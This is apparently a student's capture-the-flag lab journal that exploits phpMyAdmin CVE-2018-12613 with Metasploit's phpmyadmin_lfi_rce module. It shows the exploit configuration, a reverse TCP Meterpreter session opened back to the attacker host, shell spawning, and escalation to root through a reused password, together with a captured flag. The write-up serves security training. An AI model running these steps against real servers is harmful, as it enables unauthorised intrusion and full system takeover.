# Technical Journal: Metasploit Framework - phpMyAdmin Exploitation

## Finding phpMyAdmin Exploits in Metasploit

### Locating Modules
```bash
find /usr/share/metasploit-framework/modules/ | grep "phpmyadmin"
```

**Results:**

- `/usr/share/metasploit-framework/modules/exploits/multi/http/phpmyadmin_3522_backdoor.rb`
- `/usr/share/metasploit-framework/modules/exploits/multi/http/phpmyadmin_null_termination_exec.rb`
- `/usr/share/metasploit-framework/modules/exploits/multi/http/phpmyadmin_preg_replace.rb`
- `/usr/share/metasploit-framework/modules/exploits/multi/http/phpmyadmin_lfi_rce.rb`
- `/usr/share/metasploit-framework/modules/exploits/unix/webapp/phpmyadmin_config.rb`
- `/usr/share/metasploit-framework/modules/post/linux/gather/phpmyadmin_credsteal.rb`
- `/usr/share/metasploit-framework/modules/auxiliary/scanner/http/phpmyadmin_login.rb`

## Vulnerability Research

### Selected Exploit Module
```bash
grep 2018-12613
```

**Exploit Information:**

- **Module:** `exploit/multi/http/phpmyadmin_lfi_rce`
- **CVE:** CVE-2018-12613
- **Affected Version:** phpMyAdmin 4.8.x before 4.8.2

### Vulnerability Description

An issue was discovered in phpMyAdmin 4.8.x before 4.8.2, in which an attacker can include (view and potentially execute) files on the server. The vulnerability comes from a portion of code where pages are redirected and loaded within phpMyAdmin, and an improper test for whitelisted pages. An attacker must be authenticated, except in the `$cfg['AllowArbitraryServer'] = true` case (where an attacker can specify any host he/she is already in control of, and execute arbitrary code on phpMyAdmin) and the `$cfg['ServerDefault'] = 0` case (which bypasses the login requirement and runs the vulnerable code without any authentication).

## Module Options
```bash
msf6 > use exploit/multi/http/phpmyadmin_lfi_rce
msf6 exploit(multi/http/phpmyadmin_lfi_rce) > options
```

**Required Parameters:**

- **PASSWORD:** Password to authenticate with (no default)
- **Proxies:** Proxy chain configuration (optional)
- **RHOSTS:** Target host(s) - REQUIRED

## Exploitation

### Configuring the Exploit
```bash
msf6 exploit(multi/http/phpmyadmin_lfi_rce) > set PASSWORD gandalfthewhite
msf6 exploit(multi/http/phpmyadmin_lfi_rce) > set RHOSTS 10.0.5.28
```

**Configuration:**

- PASSWORD => gandalfthewhite
- RHOSTS => 10.0.5.28

### Running the Exploit
```bash
msf6 exploit(multi/http/phpmyadmin_lfi_rce) > run
```

**Result:**
```
[*] Started reverse TCP handler on 10.0.17.94:4444
[*] Sending stage (40004 bytes) to 10.0.5.28
[*] Meterpreter session 1 opened (10.0.17.94:4444 -> 10.0.5.28:47284) at 2025-11-17 17:22:23 -0500
[-] 10.0.5.28:80 - Failed to drop database tkpqv. Might drop when your session closes.
```

### Verifying Session
```bash
meterpreter > guid
```

**Session GUID:** `5d4d2e9c-6610-4883-b9b6-ad5fbead1cd8`
```bash
meterpreter > sessions
meterpreter > sessions 1
[*] Session 1 is already interactive.
```

## Post-Exploitation

### Getting Interactive Shell
```bash
meterpreter > shell
Process 255928 created.
Channel 0 created.
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

**Initial Access:**
```
www-data@nancurunir:/usr/share/phpmyadmin$
```

### Privilege Escalation to Gandalf
```bash
www-data@nancurunir:/usr/share/phpmyadmin$ su gandalf
Password: gandalfthewhite
```

**Result:** Successfully switched to gandalf user

### User Flag
```bash
gandalf@nancurunir:~$ cd /home/gandalf
gandalf@nancurunir:/home/gandalf$ ls
gandalf@nancurunir:/home/gandalf$ cat user-flag.txt
```

**User Flag:** `82745644-c7f3-4250-acba-aa453abb2249`

### Escalating to Root
```bash
gandalf@nancurunir:/home/gandalf$ sudo su root
Password: gandalfthewhite
```

**Result:** Root access obtained
```
root@nancurunir:/usr/share/phpmyadmin#
```

## Attack Chain
```
Metasploit module search → CVE-2018-12613 research → 
configure exploit → set PASSWORD/RHOSTS → run exploit → 
meterpreter session → spawn shell → su gandalf → 
user flag → sudo su root → root access
```

## Flags

- **User Flag:** `82745644-c7f3-4250-acba-aa453abb2249`

## Key Takeaways

### Why This Exploit Worked:

- Target running vulnerable phpMyAdmin 4.8.1
- Had valid credentials (gandalfthewhite) for authentication
- Exploit leveraged LFI to achieve RCE
- Meterpreter payload provided stable post-exploitation access

### Vulnerabilities Exploited:

- **CVE-2018-12613** - phpMyAdmin LFI leading to RCE
- **Password reuse** - Same password for phpMyAdmin and system user
- **Sudo privileges** - gandalf user could escalate to root with password

### Reflection:
- **Overall** - I had some trouble finding an exploit but once I found it, the rest just worked by itself.